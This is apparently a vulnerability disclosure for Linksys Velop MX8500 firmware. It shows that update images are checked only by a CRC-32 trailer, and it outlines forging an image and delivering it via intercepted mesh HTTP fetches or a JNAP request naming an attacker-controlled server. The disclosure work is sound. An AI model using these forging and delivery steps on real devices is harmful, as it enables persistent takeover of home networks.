# Linksys Velop MX8500 (MX8503) — Firmware update has no signature verification: a POSIX CRC32 in the `.LINKSYS.` trailer is the only check, so forged images pass `fwcc` and `fwupd`

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-345 (Insufficient Verification of Data Authenticity) |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (mesh child node pulling its image from the master over plain HTTP, no credentials); 7.2 `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` for the admin-authenticated web-upload / JNAP server-URL paths |
| Affected firmware | `FW_MX8500_1.0.11.208937_prod.img` (1.0.11.208937, platform `diablo`, Qualcomm IPQ807x, built 2021-10-14) |
| SHA-256 | `f2cc8640e315a922f4c25704dd5807c9017745b13882692f5760fcca315cc957` |
| Vendor | Linksys (Belkin International) |
| Firmware ID | B10-22 |
| Report date | 2026-12-29 |

## Summary

Firmware 1.0.11.208937 of the Linksys Velop MX8500 (MX8503) installs update images without any cryptographic
signature verification. Every update path — the cloud/auto updater `/usr/sbin/fwupd`, the mesh distribution
(`update_nodes` / `update_slave`) and the web-upload flash script `/usr/sbin/update` — hands the image to
`/usr/sbin/fwcc verify_signature`, whose only checks are the `.LINKSYS.` magic of the 256-byte image trailer and a
POSIX `cksum` (CRC-32) stored next to it; the GPG branch of the script is dead in this build. An attacker who can
supply an image therefore installs arbitrary firmware by re-stamping 8 ASCII bytes: anyone on the mesh/LAN segment who
intercepts the child node's plain-HTTP fetch (`http://<master>/cache/<file>`), or holds the admin password (web
upload, or JNAP `UpdateFirmwareNow` with an attacker-chosen `http:` server). Confirmed in full-system QEMU with the
vendor userland: a forged image is rejected by the vendor gate only while its checksum is stale and accepted (exit 0)
after re-stamping, and the vendor `fwupd` fetches it over plaintext HTTP from an attacker-controlled server.

## Vulnerability Details

### Update chain (all paths in the UBIFS rootfs)

| Path | Entry | Verification | Write |
|---|---|---|---|
| Cloud / auto OTA | `fwupd -m N [-u URL]` (`etc/init.d/service_autofwup.sh:121,123`) | shell command `"/usr/sbin/fwcc verify_signature <file> > /dev/null"`, built and executed in `fwupd` VA 0x1df30–0x1df64 (snprintf 0x1df48, `system` 0x1df50, `job->verified = (rc == 0)` at 0x1df54–0x1df64) | internal flasher (`libnand-writer.so`), then `fw_setenv boot_part`, reboot |
| Mesh child nodes | `update_slave:174,176` `fwupd -m 2 -U http://$SERVER_CACHE/$FIRMWARE` | same `fwcc` call inside `fwupd` | same flasher |
| Web upload (admin) | `www/fwupdate.html:135-137` (multipart POST to `/jcgi/` with `X-JNAP-Action: updatefirmware`; the page is behind lighttpd Basic auth realm `admin`, `etc/init.d/service_httpd/lighttpd-rainier-conf.lua:49-58`, and `www/ui/cgi/jcgi.cgi:243-265` validates the JNAP session) → `jcgi.cgi:70` → `usr/local/lib/lua/5.1/firmware-update.lua` (Lua 5.1 bytecode, constant `update %s > /dev/null 2>&1` at file offset 0x152) | `/usr/sbin/update:62` `source /usr/sbin/fwcc verify_signature $FirmwareImage` | `flash_erase` / `nandwrite` (`update:44,47`) |

`fwupd` links no cryptographic library (`readelf -d`: libcurl, libstdc++, libhdk, libnand-writer, …; no md5/sha/rsa
symbol or string in the binary). A failed `fwcc` call does stop the OTA path — `cmp r8,#0; beq 0x1bda4` at
0x1bbf4 leads to `ERROR: Verifying image` / `verification failed` (strings 0x22982 / 0x22999) and deletes the
download — so the CRC check is enforced, but it is the only check.

### Root cause: `verify_linksys_header()` (`usr/sbin/fwcc:15-65`)

![image](image/1.png)

`verify_signature()` (fwcc:264-271) calls `verify_signature_gpg` only if `/etc/fwcaps.sig` exists; in this production
image it does not, so every caller goes straight to `verify_linksys_header`. The trailer of the stock image (last
256 bytes) is `.LINKSYS.` | `01` header version | `00040` header length | `7MX8500` SKU | bytes 33-40 = `42B690EC` |
byte 41 = `0` (`sign_type`) | 7 spaces (`signer`) | `K0000000` | `F03D76B0` (rootfs offset). `42B690EC` is exactly
`cksum` of the first 64,356,096 bytes (1119260908), i.e. the only "authorization" an image carries is a
non-cryptographic CRC-32 that anyone can recompute. `sign_type` and `signer` are parsed at :41-42 and never tested;
the SKU check is commented out at :56-62. The FIT header of the image carries only `hash@1` (crc32) and `hash@2`
(sha1) nodes — no `signature` node.

![image](image/2.png)

The GPG branch cannot rescue this: `check_gpg_signature` (fwcc:140-168) needs `gpg` and the key-unwrapping tool
`fwkey`, neither of which is shipped (no `gpg*`, `fwkey*`, `keydata*`, `fwcaps.sig` anywhere in the rootfs), and
`fwupd` itself gates its "signed" mode on the same missing file (embedded shell string: `[ -e /etc/fwcaps.sig ] &&
Signed=$(cat /etc/fwcaps.sig); if [ "$Region" == "US" ] && [ "$ProdType" == "production" ] && [ "$Signed" == "signed" ];
then exit 1; fi`). Even if enabled, that branch fails open to `verify_linksys_header` for non-US/non-production units
(fwcc:243-251), and its trust anchor would be fetched in-band from the update server (`/api/v2/key`, fwcc:96-138).

### Delivery paths an attacker can use

![image](image/3.png)

A mesh **child** node never verifies where its firmware comes from: `update_slave` builds
`http://$(sysevent get master::ip)/cache/<file>` (lines 130 and 174) and runs `fwupd -m 2 -U <url>` (line 176) —
plaintext HTTP, no TLS, no token. An attacker on the same LAN/backhaul segment who can answer that request
(ARP spoofing, rogue master) delivers an arbitrary image; the update is triggered by the master's MQTT command
(`pub_fwup_update`, `update_nodes:119`), which was not assessed for broker authentication.

![image](image/4.png)

The JNAP action `http://linksys.com/jnap/firmwareupdate/UpdateFirmwareNow` (`JNAP/modules/firmwareupdate_server.lua:41-47`)
passes `input.updateServerURL` to `updateNow`, which accepts `http:` URLs and stores them as `fwup_altserver_uri`;
`service_autofwup.sh:96,121` then runs `fwupd -m ${UPDATEMODE} -u ${ALTSERVERURL}` (default server
`https://update1.linksys.com`, `etc/system_defaults:1589`). `fwupd` asks that server for `/api/v2/fw/update?…` and
downloads whatever `download_url` the answer names — without TLS and, as shown above, without any signature check.

## Proof of Concept

1. **Forge the image** (`poc/forge_image.py`, Python standard library only). `/etc/version` is stored uncompressed in
   its own UBIFS data node at file offset 0xa44148; the script changes the version (`1.0.11.208937` →
   `1.0.11.208938`), recomputes the data-node header CRC and re-stamps the trailer — 13 bytes of the 64,356,352 differ
   from the stock image; the `checksum` algorithm is the public POSIX one:
   ```
   $ python3 -I poc/forge_image.py FW_MX8500_1.0.11.208937_prod.img forged.img
   [1] payload   : /etc/version data node @0xa44148 (len 62): b'1.0.11.208937' -> b'1.0.11.208938'
   [2] node CRC  : 0x42f579c6 -> 0xc56d6509 (UBIFS data-node header @0xa4414c)
   [3] trailer   : POSIX cksum of first 64356096 bytes = 2002787168 -> 77601B60 (vendor: 42B690EC)
   ```
   `head -c 64356096 forged.img | cksum` prints `2002787168`, i.e. the new trailer field. Re-extracting `forged.img` with
   `ubi_reader` yields a rootfs identical to the stock one except `/etc/version`. `--stale` gives the control image (same
   payload edits, vendor checksum).
2. **Deliver it**, depending on the attacker's position:
   - mesh/LAN on-path: answer the child node's `GET /cache/<file>` (`update_slave:174`) with the forged image;
   - admin: upload it at `http://<device>/fwupdate.html` (`/usr/sbin/update` flashes it), or send
     `POST /JNAP/` with `X-JNAP-Action: http://linksys.com/jnap/firmwareupdate/UpdateFirmwareNow` and
     `{"updateServerURL":"http://<attacker>/"}`; the attacker's server answers `/api/v2/fw/update?…` with a JSON
     object naming the forged image in `download_url` (lab copy: built in `poc/poc_guest.sh` section B1).
3. **Device-side result** — next section. `bash poc/run_emulation.sh` (`RF=<extracted rootfs> FW=<vendor image>`)
   repeats steps 1–2 inside the emulated device.

## Emulation Verification

- **Level**: full-system QEMU (Level 1). `qemu-system-arm` 10.2.1, `virt,highmem=off`, Cortex-A15 (TCG, 4 vCPUs, 900 MiB),
  Debian `vmlinuz-6.1.0-50-armmp` + virtio-net modules, the vendor UBIFS rootfs packed as one initramfs with a small `/lab`
  fragment; the vendor `/sbin/init`, `service_*` scripts, lighttpd and `jnap` run unmodified. The designated
  `emu_boot_probe.py` harness reports `BootFail` (`emulation_evidence/boot.json`: it starts lighttpd before the firmware has
  generated `/etc/lighttpd.conf`); through the vendor init chain the firmware's lighttpd answers after ≈165 s (Codex pass:
  `emulation_evidence/README_run.md`, `run3/`; this pass: `report_run/`).
- **Command** (full argv in `emulation_evidence/report_run/qemu-command.txt`, driver `poc/vm_poc.py`):
  ```
  RF=<extracted rootfs> FW=FW_MX8500_1.0.11.208937_prod.img bash poc/run_emulation.sh   # forge + pack + boot + PoC
  qemu-system-arm -M virt,highmem=off -cpu cortex-a15 -accel tcg -m 900 -smp 4 -kernel vmlinuz-6.1.0-50-armmp \
    -initrd run5.cpio -append 'console=ttyAMA0,115200 rdinit=/lab/init loglevel=7 panic=-1' \
    -netdev user,id=n0,restrict=on,net=192.168.1.0/24,hostfwd=tcp:127.0.0.1:<port>-192.168.1.1:80 \
    -device virtio-net-device,netdev=n0        # no disk, no route to the host or the Internet
  ```
  Lab stand-ins: Debian 6.1 kernel instead of the vendor 4.4.60 (IPQ807x) kernel; in the packed copy one line of
  `etc/system/wait` runs `qrtr-ns` in the background (in the foreground it blocks the init chain on the VM); the `/tmp`
  tmpfs is enlarged to 280 MiB (default 100 MiB); the attacker's server is the firmware's own lighttpd started on guest
  loopback 127.0.0.1:8090 (`poc/lighttpd-attacker.conf`).
- **Web surface** (raw responses in `emulation_evidence/report_run/`): `GET /` → `HTTP/1.1 200 OK` (Linksys Smart Wi-Fi
  page, +163 s); `GET /fwupdate.html` → `401 Unauthorized`, `WWW-Authenticate: Basic realm="admin"`; `POST /JNAP/` with
  `X-JNAP-Action: http://linksys.com/jnap/firmwareupdate/UpdateFirmwareNow` and no credentials →
  `{"result": "_ErrorUnauthorized", "error": "Invalid authorization credentials ''"}`.
- **Observed — vendor gate** (`poc_guest.sh` as `/lab/poc.sh`, run5, 2026-12-29 12:36–12:44 CST; it starts once
  `system-status=started`, `jnap-status=ready`): no `/etc/fwcaps.sig`, `/etc/keydata`, `gpg` or `fwkey`; the image is
  re-forged inside the guest with busybox `cp`/`dd` only (13 payload bytes + node CRC) and the vendor script decides:

  ![image](image/5_emulation.png)

- **Observed — vendor updater against the attacker's server**: `fwupd -m 2 -u http://127.0.0.1:8090 -d` (the argument form
  of `service_autofwup.sh:121`) fetches the forged image over plaintext HTTP, passes it to `fwcc` and enters the flasher;
  `fwupd -m 2 -U …` (mesh child form) stops earlier because it first asks `https://update1.linksys.com`:

  ![image](image/6_emulation.png)

| Static claim | Dynamic result |
|---|---|
| No signing facilities (fwcc:266 falls through) | `ls /etc/fwcaps.sig /etc/keydata` → No such file; `which gpg fwkey` → nothing |
| Gate is magic + CRC-32 only, nothing secret needed | forged image: exit 2 / `Checksum Error` with the vendor checksum, exit 0 / `verify_linksys_header: success` after re-stamping; stock image exit 0; in-guest `cksum` 2002787168 and md5 `6872e661…` equal the host-side `forge_image.py` output |
| `fwupd` takes `download_url` from the server and trusts the CRC gate | `signed: false` accepted, `64356352 / 64356352`, `Image verification succeeded (1)`, `Flashing..`, `partition=/dev/mmcblk0p16` |

- **Not shown**: the erase/write and reboot (no NAND/eMMC in the VM: fwupd waited in `Flashing..` until the lab's 200 s
  timeout, `QuitHandler: sig = 15`); the authenticated web-upload and JNAP requests themselves (only their 401 /
  `_ErrorUnauthorized` answers; `fwupd` was started with the arguments `service_autofwup.sh:121` builds); the mesh child
  fetch of `update_slave:174` and the master-side `/cache/` rule (static evidence only, the device was not in mesh mode);
  the MQTT broker ACL of the master→child trigger; the bootloader (U-Boot is not part of the image).

## Impact

Whoever can supply an update image gains full, persistent control of the router: arbitrary code as root on every boot (the image is flashed
wholesale, no component is authenticated) — the administrative web server, JNAP daemon, Wi-Fi/backhaul configuration and all traffic passing
through the node. Because the mesh hands one image to every child node over plaintext HTTP, a single on-path attacker on the LAN can
compromise the whole mesh. There is no anti-rollback: the version is whatever the image/server says (`fwup_version_compare=0`, `etc/system_defaults:1592`).

## Suggested Remediation

1. Sign every release image (e.g. RSA-3072/ECDSA/Ed25519 over the image body) and put the public key in the
   read-only rootfs/bootloader; make `fwcc verify_signature` (and `/usr/sbin/update`) reject unsigned images instead
   of falling back to `verify_linksys_header` — a CRC-32 is an integrity check against corruption, not authenticity.
2. Serve firmware over TLS with certificate pinning; refuse `http:` values for `updateServerURL`
   (`firmwareupdate.lua:223-231`) and authenticate the master→child distribution (`update_slave`).
3. Enforce signature verification in the bootloader as well (signed FIT / secure boot chain), so a bypass of the
   OS-level check cannot result in execution of unauthorised code.

## References

- Firmware URL: https://downloads.linksys.com/support/assets/firmware/FW_MX8500_1.0.11.208937_prod.img
- Firmware ID: B10-22 (SHA-256 `f2cc8640e315a922f4c25704dd5807c9017745b13882692f5760fcca315cc957`)
- Evidence: `image/` (shot.py renders), `emulation_evidence/` (boot + PoC logs: `README_run.md`, `report_run/`),
  `poc/` (forge_image.py, run_emulation.sh, pack_poc.py, vm_poc.py, poc_guest.sh, init.sh, lighttpd-attacker.conf, serial_cmd.py, make_shots.py)
- Sibling report for the same update code in Linksys Velop MX5300: `cve_reports/Linksys/Velop_MX5300__B08-03/`

## Verification notes

Everything below was re-checked against the firmware file (SHA-256 above) after extracting the UBI volume `ubifs`
with `ubi_reader` (`-s 6291456`); paths are rootfs-relative.

- Confirmed: `usr/sbin/fwcc:15-65` (magic 26-31, cksum 47-54, SKU commented 56-62), `:264-271`; `fwupd` shell-out at
  VA 0x1df30–0x1df64 and failure branch 0x1bbf4/0x1bda4 (capstone); `firmwareupdate.lua:212-236`;
  `JNAP/modules/firmwareupdate_server.lua:41-47`; `service_autofwup.sh:93-127`; `update_slave:11,130,174,176`;
  trailer bytes 1-64 as quoted, `cksum` of the first 64,356,096 bytes = 1119260908 = 0x42B690EC; no
  `fwcaps.sig`/`gpg`/`fwkey`/`keydata` in the rootfs; FIT has `hash@1`(crc32)/`hash@2`(sha1) and no signature node.
- Line-number corrections to the original report (`state/batch_10_reports/B10-22/report.md`): `verify_signature()`
  is fwcc:**264-271** (cited 254-263; 255-262 is `check_signature()`); `verify_signature_gpg` is :222-253 (cited
  227-252); `check_gpg_signature` :140-168 (cited 139-166); `update_key_data` :96-138 (cited 100-137); magic check
  :26-31 (cited 20-33); SKU check commented :56-62 (cited 60-64); `fwupd -m … -u …` is `service_autofwup.sh:121`
  (cited 113-117); `fwupd -m 2 -U $URL` is `update_slave:176` (cited 182); the master caches with `fwupd -m 2 -D`
  (`update_nodes:103`), not `-C`.
- **New finding**: the original report calls `/usr/sbin/update` a legacy script "with no caller in this build". It is
  the handler of the authenticated web-upload form: `www/fwupdate.html:135-137` → `www/ui/cgi/jcgi.cgi:70`
  (`['updatefirmware'] = require('firmware-update')`) → `firmware-update.lua` (bytecode constant `update %s > /dev/null
  2>&1` at file offset 0x152) → `/usr/sbin/update:62`. This adds a third entry point with the same CRC-only gate
  (static evidence only here; the upload form itself was not exercised).
- `fwupd` also contains its own `/etc/fwcaps.sig` gate (embedded shell string, see above), consistent with the report.
